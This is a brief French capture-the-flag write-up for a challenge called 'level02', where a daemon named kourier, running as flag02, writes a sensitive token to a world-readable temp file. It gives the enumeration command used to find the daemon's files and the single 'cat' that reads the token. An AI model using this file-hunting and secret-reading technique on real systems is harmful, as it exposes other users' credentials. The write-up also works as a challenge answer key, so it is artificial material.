# level02 — kourier

## Cible
Un daemon `kourier` tourne en tant que flag02 (service systemd
`kourier.service`, PID 561).

## Vulnérabilité
Le daemon écrit un token sensible dans un fichier temporaire
`/tmp/kourier_delivery.tmp` **lisible par level02**. → fuite d'information
via un fichier temporaire world-readable.

## Découverte
    find / -user flag02 2>/dev/null
    # -> /proc/561 + cgroup kourier.service + /tmp/kourier_delivery.tmp

## Exploitation
    cat /tmp/kourier_delivery.tmp
